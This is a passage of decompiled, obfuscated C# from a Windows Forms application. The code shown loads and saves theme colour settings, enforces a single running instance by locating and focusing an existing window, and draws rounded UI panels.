							num = 790572134;
							num32 = num;
						}
						else
						{
							num = 2043467874;
							num32 = num;
						}
						continue;
					}
					case 22u:
						text14 = text2;
						num = (int)(num2 * 404425531) ^ -535323870;
						continue;
					case 13u:
					{
						int num25;
						if (text8 == _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-191876444))
						{
							num = 633380878;
							num25 = num;
						}
						else
						{
							num = 1524669785;
							num25 = num;
						}
						continue;
					}
					case 12u:
						text12 = text2;
						num = ((int)num2 * -1202162189) ^ -1725256295;
						continue;
					case 2u:
					{
						int num12;
						if (!(text8 == _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-730186442)))
						{
							num = 19664739;
							num12 = num;
						}
						else
						{
							num = 1708264147;
							num12 = num;
						}
						continue;
					}
					case 44u:
					{
						int num30;
						int num31;
						if (text14 != null)
						{
							num30 = 377943771;
							num31 = num30;
						}
						else
						{
							num30 = 1645678783;
							num31 = num30;
						}
						num = num30 ^ (int)(num2 * 883960218);
						continue;
					}
					case 57u:
					{
						int num18;
						int num19;
						if (text11 != null)
						{
							num18 = 2128468234;
							num19 = num18;
						}
						else
						{
							num18 = 223618853;
							num19 = num18;
						}
						num = num18 ^ ((int)num2 * -1062796918);
						continue;
					}
					case 24u:
						text9 = array[num16];
						num = 1526251525;
						continue;
					case 55u:
						num7 = text9.IndexOf('=');
						num = ((int)num2 * -1525120290) ^ 0x77DC0D13;
						continue;
					case 48u:
						text10 = text2;
						num = ((int)num2 * -721242777) ^ 0x1F28F445;
						continue;
					case 4u:
					{
						int num34;
						int num35;
						if (text10 == null)
						{
							num34 = 998419099;
							num35 = num34;
						}
						else
						{
							num34 = 1431406318;
							num35 = num34;
						}
						num = num34 ^ (int)(num2 * 621474155);
						continue;
					}
					case 25u:
					{
						int num33;
						if (text8 == _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-2104341085))
						{
							num = 1566814294;
							num33 = num;
						}
						else
						{
							num = 1268969609;
							num33 = num;
						}
						continue;
					}
					case 59u:
						num = (int)((num2 * 223806781) ^ 0x74641FCB);
						continue;
					case 26u:
						num = (int)(num2 * 2004641063) ^ -1044474473;
						continue;
					case 29u:
					{
						int num28;
						if (num16 >= array.Length)
						{
							num = 917543008;
							num28 = num;
						}
						else
						{
							num = 1446085950;
							num28 = num;
						}
						continue;
					}
					case 20u:
						text13 = text2;
						num = (int)((num2 * 1754041134) ^ 0x5EC4420E);
						continue;
					case 1u:
						text14 = null;
						text11 = null;
						text5 = null;
						text6 = null;
						num = (int)(num2 * 1151987619) ^ -47110178;
						continue;
					case 30u:
					{
						int num21;
						int num22;
						if (File.GetLastWriteTime(text7) > File.GetLastWriteTime(path))
						{
							num21 = 11104854;
							num22 = num21;
						}
						else
						{
							num21 = 657059586;
							num22 = num21;
						}
						num = num21 ^ (int)(num2 * 653427073);
						continue;
					}
					case 43u:
					{
						int num15;
						if (text8 == _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1611029181))
						{
							num = 1157029289;
							num15 = num;
						}
						else
						{
							num = 1043978183;
							num15 = num;
						}
						continue;
					}
					case 33u:
						_5d(_MJ[6]);
						return;
					case 0u:
						num16 = 0;
						num = (int)(num2 * 1794192664) ^ -895491177;
						continue;
					case 54u:
					{
						int num9;
						int num10;
						if (!File.Exists(text7))
						{
							num9 = -835680708;
							num10 = num9;
						}
						else
						{
							num9 = -932461120;
							num10 = num9;
						}
						num = num9 ^ ((int)num2 * -250045310);
						continue;
					}
					case 19u:
						jF = new _jF(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1273447416), _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1396996823), _yG(ColorTranslator.FromHtml(text4)).R > 128, text4, text10, text14, text11, text5, text6 ?? text5, text13 ?? _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1259724235), text ?? _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1922490998), text12 ?? _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-184984187));
						num = 1550834072;
						continue;
					case 40u:
					{
						int num29;
						if (text8 == _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1876349072))
						{
							num = 2071287865;
							num29 = num;
						}
						else
						{
							num = 443112097;
							num29 = num;
						}
						continue;
					}
					case 5u:
						num = (int)(num2 * 363744104) ^ -1363706587;
						continue;
					case 58u:
						_5d(jF);
						num = ((int)num2 * -1623684213) ^ -5542445;
						continue;
					case 46u:
					{
						int num26;
						int num27;
						if (!File.Exists(path))
						{
							num26 = 1875981266;
							num27 = num26;
						}
						else
						{
							num26 = 2103637530;
							num27 = num26;
						}
						num = num26 ^ ((int)num2 * -1758324173);
						continue;
					}
					case 7u:
						text11 = text2;
						num = ((int)num2 * -887851541) ^ -2087410150;
						continue;
					case 9u:
						num = ((int)num2 * -1696681535) ^ -332295164;
						continue;
					case 50u:
						num = (int)(num2 * 1325995650) ^ -1047136119;
						continue;
					case 27u:
						text13 = null;
						text = null;
						text12 = null;
						num = ((int)num2 * -315053265) ^ -1508859918;
						continue;
					case 41u:
						text5 = text2;
						num = ((int)num2 * -358185730) ^ -2084254707;
						continue;
					case 11u:
					{
						int num24;
						if (!(text8 == _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1104310174)))
						{
							num = 581244173;
							num24 = num;
						}
						else
						{
							num = 1801654914;
							num24 = num;
						}
						continue;
					}
					case 49u:
						num = ((int)num2 * -2055258311) ^ -1638457736;
						continue;
					case 10u:
						text2 = text9.Substring(num7 + 1).Trim();
						num = ((int)num2 * -1890141922) ^ -190003144;
						continue;
					case 35u:
						num16++;
						num = 493455287;
						continue;
					case 38u:
					{
						int num20;
						if (text8 == _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-292786344))
						{
							num = 98115716;
							num20 = num;
						}
						else
						{
							num = 2086708661;
							num20 = num;
						}
						continue;
					}
					case 32u:
						text4 = null;
						num = ((int)num2 * -51519272) ^ 0x25BC2EB6;
						continue;
					case 18u:
					{
						int num17;
						if (!File.Exists(path))
						{
							num = 1221926415;
							num17 = num;
						}
						else
						{
							num = 750068342;
							num17 = num;
						}
						continue;
					}
					case 51u:
					{
						int num13;
						int num14;
						if (num7 > 0)
						{
							num13 = -1425321854;
							num14 = num13;
						}
						else
						{
							num13 = -1992343311;
							num14 = num13;
						}
						num = num13 ^ ((int)num2 * -672537948);
						continue;
					}
					case 8u:
						text4 = text2;
						num = (int)(num2 * 455837113) ^ -1529567656;
						continue;
					case 23u:
						text7 = _Gh();
						num = (int)((num2 * 1346984635) ^ 0x25C5D51);
						continue;
					case 37u:
					{
						int num11;
						if (text8 == _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(538646216))
						{
							num = 359128487;
							num11 = num;
						}
						else
						{
							num = 448652999;
							num11 = num;
						}
						continue;
					}
					case 45u:
						array = File.ReadAllLines(path);
						num = ((int)num2 * -1753801601) ^ -1978825171;
						continue;
					case 53u:
						text3 = text2;
						num = ((int)num2 * -1118156996) ^ -554143257;
						continue;
					case 21u:
						_5d(_aM(text3));
						num = 733812824;
						continue;
					case 14u:
					{
						int num8;
						if (text3 == _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1162124772))
						{
							num = 1282992289;
							num8 = num;
						}
						else
						{
							num = 2147461831;
							num8 = num;
						}
						continue;
					}
					case 52u:
						text10 = null;
						num = ((int)num2 * -836597289) ^ -934407833;
						continue;
					case 56u:
						text8 = text9.Substring(0, num7).Trim();
						num = (int)((num2 * 1795173112) ^ 0x3B41977C);
						continue;
					case 42u:
						path = text7;
						num = 52042880;
						continue;
					case 15u:
					{
						int num3;
						int num4;
						if (text4 == null)
						{
							num3 = -527311323;
							num4 = num3;
						}
						else
						{
							num3 = -803574680;
							num4 = num3;
						}
						num = num3 ^ ((int)num2 * -1155892578);
						continue;
					}
					case 36u:
						text3 = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1573520096);
						num = 772908894;
						continue;
					case 17u:
						num = ((int)num2 * -371486152) ^ 0x3FA34695;
						continue;
					case 3u:
						text = text2;
						num = ((int)num2 * -20556275) ^ 0x66D73BAC;
						continue;
					case 6u:
						return;
					}
					break;
				}
			}
		}
		catch
		{
			while (true)
			{
				int num36 = 174202015;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num36 ^ 0xDEF749E)) % 3)
					{
					case 2u:
						break;
					default:
						return;
					case 1u:
						goto IL_0826;
					case 0u:
						return;
					}
					break;
					IL_0826:
					_5d(_MJ[6]);
					num36 = ((int)num2 * -1385961742) ^ 0x288331E0;
				}
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static bool _lb(string P_0, _jF P_1, out string P_2)
	{
		P_2 = null;
		try
		{
			List<string> list = new List<string>();
			if (!(P_0 == _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(2118262706)))
			{
				goto IL_0210;
			}
			while (true)
			{
				int num = -1854694516;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1935606986)) % 10)
					{
					case 7u:
						break;
					case 8u:
						list.Add(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1064063487) + ColorTranslator.ToHtml(P_1._dI));
						list.Add(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(478928531) + ColorTranslator.ToHtml(P_1._Kh));
						num = -725180172;
						continue;
					case 5u:
						list.Add(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-240506857) + ColorTranslator.ToHtml(P_1._Pj));
						num = -1549042593;
						continue;
					case 1u:
						list.Add(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-892792029));
						num = -226829791;
						continue;
					case 6u:
						goto end_IL_0020;
					case 3u:
						list.Add(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-444718804) + ColorTranslator.ToHtml(P_1._AK));
						list.Add(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(248707022) + ColorTranslator.ToHtml(P_1._Pk));
						num = -1031726036;
						continue;
					case 9u:
						list.Add(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-34435099) + ColorTranslator.ToHtml(P_1._Af));
						num = -719105652;
						continue;
					case 0u:
						list.Add(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1238348192) + ColorTranslator.ToHtml(P_1._UD));
						list.Add(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(169186405) + ColorTranslator.ToHtml(P_1._hH));
						num = -1815796625;
						continue;
					case 2u:
					{
						int num3;
						int num4;
						if (P_1 == null)
						{
							num3 = 535125794;
							num4 = num3;
						}
						else
						{
							num3 = 1501830905;
							num4 = num3;
						}
						num = num3 ^ (int)(num2 * 349749996);
						continue;
					}
					default:
						goto IL_0210;
					}
					break;
				}
				continue;
				end_IL_0020:
				break;
			}
			list.Add(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(674127457) + ColorTranslator.ToHtml(P_1._Tj));
			goto IL_0228;
			IL_0228:
			try
			{
				File.WriteAllLines(_hi(), list.ToArray(), new UTF8Encoding(encoderShouldEmitUTF8Identifier: false));
			}
			catch
			{
				File.WriteAllLines(_Gh(), list.ToArray(), new UTF8Encoding(encoderShouldEmitUTF8Identifier: false));
			}
			return true;
			IL_0210:
			list.Add(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1029292004) + P_0);
			goto IL_0228;
		}
		catch (Exception ex)
		{
			P_2 = ex.Message;
			return false;
		}
	}

	[DllImport("user32.dll", EntryPoint = "EnumWindows")]
	private static extern bool _jA(_iH P_0, IntPtr P_1);

	[DllImport("user32.dll", EntryPoint = "GetWindowThreadProcessId")]
	private static extern uint _iM(IntPtr P_0, out uint P_1);

	[DllImport("user32.dll", EntryPoint = "IsWindowVisible")]
	private static extern bool _qJ(IntPtr P_0);

	[DllImport("user32.dll", EntryPoint = "ShowWindow")]
	private static extern bool _ib(IntPtr P_0, int P_1);

	[DllImport("user32.dll", EntryPoint = "SetForegroundWindow")]
	private static extern bool _AB(IntPtr P_0);

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static bool _rc()
	{
		bool createdNew = true;
		try
		{
			_eE = new Mutex(initiallyOwned: true, _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1677562974), out createdNew);
		}
		catch
		{
			while (true)
			{
				IL_001e:
				int num = -1421285765;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -583832541)) % 3)
					{
					case 0u:
						break;
					default:
						goto end_IL_0023;
					case 2u:
						goto IL_0040;
					case 1u:
						goto end_IL_0023;
					}
					goto IL_001e;
					IL_0040:
					createdNew = true;
					num = ((int)num2 * -2071331121) ^ 0x4776145D;
					continue;
					end_IL_0023:
					break;
				}
				break;
			}
		}
		if (createdNew)
		{
			return true;
		}
		try
		{
			IntPtr _3 = default;
			while (true)
			{
				IL_005e:
				int num3 = -1297045831;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num3 ^ -583832541)) % 6)
					{
					case 5u:
						break;
					default:
						goto end_IL_0063;
					case 3u:
						_ib(_3, 9);
						num3 = (int)(num2 * 1639883664) ^ -1830537570;
						continue;
					case 1u:
						_AB(_3);
						_yc = true;
						num3 = (int)(num2 * 1423570767) ^ -657302018;
						continue;
					case 4u:
						_3 = IntPtr.Zero;
						_jA([MethodImpl(MethodImplOptions.NoInlining)] (IntPtr P_0, IntPtr P_1) =>
						{
							if (!_qJ(P_0))
							{
								while (true)
								{
									uint num6;
									switch ((num6 = 1398143068u) % 3)
									{
									case 2u:
										continue;
									case 1u:
										return true;
									}
									break;
								}
							}
							_iM(P_0, out var processId);
							try
							{
								Process processById = Process.GetProcessById((int)processId);
								string text = null;
								try
								{
									if (processById.MainModule != null)
									{
										goto IL_0057;
									}
									object obj3 = null;
									goto IL_0088;
									IL_0088:
									text = (string)obj3;
									int num7 = -1786690918;
									goto IL_005c;
									IL_0057:
									num7 = -401762953;
									goto IL_005c;
									IL_005c:
									uint num6;
									switch ((num6 = (uint)(num7 ^ -693842479)) % 3)
									{
									case 0u:
										break;
									default:
										goto end_IL_004f;
									case 2u:
										goto IL_007a;
									case 1u:
										goto end_IL_004f;
									}
									goto IL_0057;
									IL_007a:
									obj3 = processById.MainModule.FileName;
									goto IL_0088;
									end_IL_004f:;
								}
								catch
								{
								}
								if (text != null)
								{
									string fileNameWithoutExtension = default;
									while (true)
									{
										IL_009b:
										int num8 = -482163660;
										while (true)
										{
											uint num6;
											switch ((num6 = (uint)(num8 ^ -693842479)) % 11)
											{
											case 9u:
												break;
											default:
												goto end_IL_00a0;
											case 1u:
											{
												int num11;
												int num12;
												if (char.IsDigit(fileNameWithoutExtension[7]))
												{
													num11 = 446558415;
													num12 = num11;
												}
												else
												{
													num11 = 1935120889;
													num12 = num11;
												}
												num8 = num11 ^ (int)(num6 * 1474701143);
												continue;
											}
											case 8u:
											{
												int num16;
												if (!string.Equals(fileNameWithoutExtension, _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2048237844), StringComparison.OrdinalIgnoreCase))
												{
													num8 = -465596372;
													num16 = num8;
												}
												else
												{
													num8 = -1555612423;
													num16 = num8;
												}
												continue;
											}
											case 3u:
												_ih = text;
												num8 = -896707121;
												continue;
											case 7u:
											{
												int num14;
												int num15;
												if (fileNameWithoutExtension == null)
												{
													num14 = -1797621685;
													num15 = num14;
												}
												else
												{
													num14 = -1274324234;
													num15 = num14;
												}
												num8 = num14 ^ ((int)num6 * -1537138337);
												continue;
											}
											case 6u:
												fileNameWithoutExtension = Path.GetFileNameWithoutExtension(text);
												num8 = (int)((num6 * 1055614135) ^ 0x75E3679E);
												continue;
											case 4u:
											{
												int num17;
												if (!fileNameWithoutExtension.StartsWith(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(877663669), StringComparison.OrdinalIgnoreCase))
												{
													num8 = -896707121;
													num17 = num8;
												}
												else
												{
													num8 = -430642069;
													num17 = num8;
												}
												continue;
											}
											case 5u:
											{
												int num13;
												if (!string.Equals(text, Application.ExecutablePath, StringComparison.OrdinalIgnoreCase))
												{
													num8 = -1695588902;
													num13 = num8;
												}
												else
												{
													num8 = -1694892909;
													num13 = num8;
												}
												continue;
											}
											case 0u:
												_3 = P_0;
												return false;
											case 10u:
											{
												int num9;
												int num10;
												if (fileNameWithoutExtension.Length <= 7)
												{
													num9 = 594481155;
													num10 = num9;
												}
												else
												{
													num9 = 1768124182;
													num10 = num9;
												}
												num8 = num9 ^ ((int)num6 * -426622788);
												continue;
											}
											case 2u:
												goto end_IL_00a0;
											}
											goto IL_009b;
											continue;
											end_IL_00a0:
											break;
										}
										break;
									}
								}
							}
							catch
							{
							}
							return true;
						}, IntPtr.Zero);
						num3 = (int)((num2 * 572180160) ^ 0x48550E21);
						continue;
					case 0u:
					{
						int num4;
						int num5;
						if (_3 != IntPtr.Zero)
						{
							num4 = 2109829344;
							num5 = num4;
						}
						else
						{
							num4 = 1144315241;
							num5 = num4;
						}
						num3 = num4 ^ (int)(num2 * 168735786);
						continue;
					}
					case 2u:
						goto end_IL_0063;
					}
					goto IL_005e;
					continue;
					end_IL_0063:
					break;
				}
				break;
			}
		}
		catch
		{
		}
		return false;
	}

	public static GraphicsPath _Nd(Rectangle P_0, int P_1)
	{
		GraphicsPath graphicsPath = new GraphicsPath();
		int num = P_1 * 2;
		while (true)
		{
			int num2 = -144730558;
			while (true)
			{
				uint num3;
				switch ((num3 = (uint)(num2 ^ -1218406437)) % 3)
				{
				case 0u:
					break;
				case 2u:
					goto IL_002c;
				default:
					graphicsPath.AddArc(P_0.X, P_0.Bottom - num, num, num, 90f, 90f);
					graphicsPath.CloseAllFigures();
					return graphicsPath;
				}
				break;
				IL_002c:
				graphicsPath.AddArc(P_0.X, P_0.Y, num, num, 180f, 90f);
				graphicsPath.AddArc(P_0.Right - num, P_0.Y, num, num, 270f, 90f);
				graphicsPath.AddArc(P_0.Right - num, P_0.Bottom - num, num, num, 0f, 90f);
				num2 = (int)(num3 * 1440471521) ^ -1133960994;
			}
		}
	}

	public static Panel _xg(Point P_0, Size P_1, bool P_2)
	{
		Panel _ie = default;
		while (true)
		{
			int num = -856798917;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -1939272102)) % 8)
				{
				case 2u:
					break;
				case 4u:
					_ie.Paint += (object obj, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = default;
						while (true)
						{
							int num5 = 1640883854;
							while (true)
							{
								uint num6;
								switch ((num6 = (uint)(num5 ^ 0x5A08F9BB)) % 3)
								{
								case 0u:
									break;
								case 1u:
									goto IL_002e;
								default:
								{
									Pen pen = new Pen(_Kj, 1f);
									try
									{
										e.Graphics.DrawPath(pen, graphicsPath);
									}
									finally
									{
										if (pen != null)
										{
											while (true)
											{
												IL_0088:
												int num7 = 1099917272;
												while (true)
												{
													switch ((num6 = (uint)(num7 ^ 0x5A08F9BB)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_008d;
													case 2u:
														goto IL_00aa;
													case 1u:
														goto end_IL_008d;
													}
													goto IL_0088;
													IL_00aa:
													((IDisposable)pen).Dispose();
													num7 = ((int)num6 * -1193777147) ^ 0x95043A2;
													continue;
													end_IL_008d:
													break;
												}
												break;
											}
										}
									}
									graphicsPath.Dispose();
									return;
								}
								}
								break;
								IL_002e:
								graphicsPath = _Nd(new Rectangle(0, 0, _ie.Width - 1, _ie.Height - 1), 10);
								num5 = (int)(num6 * 246585217) ^ -2061541324;
							}
						}
					};
					num = -365789259;
					continue;
				case 3u:
					_ie.Region = new Region(_Nd(new Rectangle(0, 0, P_1.Width, P_1.Height), 10));
					num = (int)(num2 * 1012082517) ^ -158961760;
					continue;
				case 5u:
				{
					int num3;
					int num4;
					if (!P_2)
					{
						num3 = 1571820224;
						num4 = num3;
					}
					else
					{
						num3 = 1960975443;
						num4 = num3;
					}
					num = num3 ^ (int)(num2 * 1061229433);
					continue;
				}
				case 0u:
					_ie.BackColor = _jI;
					num = (int)(num2 * 988934872) ^ -484288751;
					continue;
				case 6u:
					_ie.Size = P_1;
					num = ((int)num2 * -750812228) ^ -1223505414;
					continue;
				case 1u:
					_ie = new Panel();
					_ie.Location = P_0;
					num = ((int)num2 * -1424276431) ^ 0x1BC38395;
					continue;
				default:
					_ie.Resize += delegate
					{
						try
						{
							_ie.Region = new Region(_Nd(new Rectangle(0, 0, _ie.Width, _ie.Height), 10));
							_ie.Invalidate();
							while (true)
							{
								int num5 = -131376989;
								while (true)
								{
									uint num6;
									switch ((num6 = (uint)(num5 ^ -254857790)) % 4)
									{
									case 2u:
										break;
									default:
										return;
									case 1u:
									{
										int num7;
										int num8;
										if (_ie.Parent == null)
										{
											num7 = -473957701;
											num8 = num7;
										}
										else
										{
											num7 = -1680365536;
											num8 = num7;
										}
										num5 = num7 ^ (int)(num6 * 1022569377);
										continue;
									}
									case 3u:
										_ie.Parent.Invalidate(new Rectangle(_ie.Left - 2, _ie.Top - 2, _ie.Width + 4, _ie.Height + 4), invalidateChildren: false);
										num5 = ((int)num6 * -83646468) ^ 0x17BC73CE;
										continue;
									case 0u:
										return;
									}
									break;
								}
							}
						}
						catch
						{
						}
					};
					return _ie;
				}
				break;
			}
		}
	}

	public static Panel _uf(Point P_0, Size P_1)
	{
		return _xg(P_0, P_1, true);
	}

	public static void _IJ(Form P_0, List<Panel> P_1)
	{
		while (true)
		{
			int num = -1080286694;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -1861057776)) % 6)
				{
				case 3u:
					break;
				default:
					return;
				case 2u:
				{
					int num5;
					int num6;
					if (P_0 == null)
					{
						num5 = -1860547426;
						num6 = num5;
					}
					else
					{
						num5 = -343451013;
						num6 = num5;
					}
					num = num5 ^ ((int)num2 * -1548555712);
					continue;
				}
				case 0u:
					return;
				case 5u:
				{
					int num3;
					int num4;
					if (P_1 != null)
					{
						num3 = 108499922;
						num4 = num3;
					}
					else
					{
						num3 = 924255302;
						num4 = num3;
					}
					num = num3 ^ (int)(num2 * 1232588040);
					continue;
				}
				case 4u:
					P_0.Paint += (object obj, PaintEventArgs e) =>
					{
						Graphics graphics = e.Graphics;
						graphics.SmoothingMode = SmoothingMode.AntiAlias;
						using List<Panel>.Enumerator enumerator = P_1.GetEnumerator();
						Rectangle rectangle = default;
						while (enumerator.MoveNext())
						{
							while (true)
							{
								Panel current = enumerator.Current;
								int num7 = 912146360;
								while (true)
								{
									uint num8;
									switch ((num8 = (uint)(num7 ^ 0x2956E9B7)) % 8)
									{
									case 0u:
										num7 = 2023568396;
										continue;
									case 3u:
										break;
									case 4u:
										goto IL_0069;
									case 1u:
										goto IL_0086;
									case 2u:
										goto IL_00a1;
									case 7u:
										goto IL_00c1;
									case 5u:
										rectangle = new Rectangle(current.Left - 4, current.Top - 4, current.Width + 8, current.Height + 8);
										num7 = (int)((num8 * 220377082) ^ 0xFA6BCE7);
										continue;
									default:
										goto IL_0114;
									}
									break;
									IL_0114:
									GraphicsPath graphicsPath = _Nd(new Rectangle(rectangle.X, rectangle.Y + 5, rectangle.Width, rectangle.Height), 18);
									try
									{
										SolidBrush solidBrush = new SolidBrush(Color.FromArgb(13, _Hj.R, _Hj.G, _Hj.B));
										try
										{
											graphics.FillPath(solidBrush, graphicsPath);
										}
										finally
										{
											if (solidBrush != null)
											{
												while (true)
												{
													IL_017a:
													int num9 = 1292061795;
													while (true)
													{
														switch ((num8 = (uint)(num9 ^ 0x2956E9B7)) % 3)
														{
														case 2u:
															break;
														default:
															goto end_IL_017f;
														case 1u:
